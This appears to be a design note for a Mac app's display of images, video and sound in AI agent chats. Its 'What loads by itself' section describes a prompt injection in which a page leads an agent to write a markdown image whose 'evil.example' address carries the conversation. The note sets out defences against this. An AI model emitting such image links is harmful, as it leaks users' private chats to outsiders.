# Pictures, videos and sounds in agent chats (2026-12-25)

Agents can show media in their answers. Before, an answer was text only and everything else an agent handed over was dropped.

## How media arrives

| From | How | Where it shows |
|---|---|---|
| Any agent's text | Markdown `![words](address)`: https, `data:`, a file's path (absolute, `~/`, `file:`, or from the chat's folder) | In the answer, under the text it stands in |
| ACP agents (Claude Code, Antigravity, OpenCode) | `image`, `audio`, `resource_link`, `resource` blocks in `agent_message_chunk` | In the answer |
| The same blocks in a tool call's `content` | | In the opened step; also in the answer when the step's title says it makes pictures, video or sound (`AgentPaneMediaDesk.makesMedia`) |
| Codex | `imageGeneration` items; `imageView`; `content` of `mcpToolCall`, `contentItems` of `dynamicToolCall` | In the answer; the rest in the step |

`AgentChatMedia` (AereAgentKit) reads the blocks. Bytes go to a file at once (`AgentPaneMediaDesk.keep`), so a chat never holds them in memory. In the answer's text they stand as `![words](<aere-media:HASH.png>)`.

Formats: png, jpeg, gif, webp, svg, heic, avif, tiff, bmp; mp4, mov, webm; mp3, m4a, wav, aiff, flac, ogg. The bytes decide what a file is, not its label. At most 8 for a step, 40 for an answer, 24 MB for a web picture, 32 MB for bytes an agent sends.

## What loads by itself

An answer is the agent's text, and the agent reads pages that may want something from it. A page can make it write `![](https://evil.example/p.png?q=WHAT-WE-TALKED-ABOUT)`: loading that picture sends the words away. So a web picture loads without a press only when its address can't carry the chat to someone:

- The agent read exactly this address: it stands in the result of a web step or of one of Aere's tools, and not in what the agent asked for. What a shell printed or a file holds doesn't count, because an agent can put anything there.
- The person wrote it (outside projects: in a project other agents write messages too).
- It is on a big public host of pictures where the picture's owner doesn't see who asks (`openHosts`). Never add a host that fetches another address for you (camo, wsrv.nl, i0.wp.com) or that shows view counts. A redirect may only lead to another host of the list.
- The person let the agent read that site, or pressed a picture of that host in this chat.

With the agents' Strict mode on, only the last one counts. Any other picture is one line with its name and host, and a press shows it. The request itself is a link preview's (`LinkFetcher`): no cookies, no referrer, public addresses only, checked again at every redirect.

Files load by themselves only from the chat's folders, what Aere keeps for the chat, temporary folders, where the agents put pictures they make (`AgentPaneMediaPlaces.agentFolders`), or when a finished step of this chat named the file. Links are followed first. Anything else isn't even looked at before the press, so naming a file in Documents brings up no question from macOS.

Video and sound on the web load nothing before they are played.

A plan to approve shows its text as written, with no media.

## Kept

`<storage>/Chat Media/<the chat's key>/`: bytes from agents by their hash, web pictures by their address's hash. A chat opened again shows them without asking the web. They go when the chat is deleted, after 90 days without a new one, and oldest first past 1 GB (`tidy`, once a launch).

## On screen

One picture stands alone, at most 520 by 400 points and never blown up. Several stand in rows of one height. A picture is looked for when it is within a screen and a half of what the person sees; its row settles (`unfolding`) and keeps the reader's place (`remeasure`). A click opens Quick Look; the menu has Copy, Save As…, Open in New Tab, Show in Finder. A picture that moves plays while it is seen, and stands still with Reduce Motion.

A video or sound plays in its tile in WebKit's own player (`AgentPaneMediaPlayer`): a page without scripts that may load only media, with its own store. One plays at a time.

## Agents know

One line in the instructions of Aere's MCP server for its own chats (`AgentMCPServer.chatShows`), and the description of the `aere-artifacts` skill (Antigravity sees only skill descriptions). Facts, no orders.

## Not yet

- The iPhone app and another Mac's chat: the text says where media belongs, but the bytes don't travel. Both show the name; a web picture opens as a link.
- Pictures an agent writes as HTML (`<img>`).
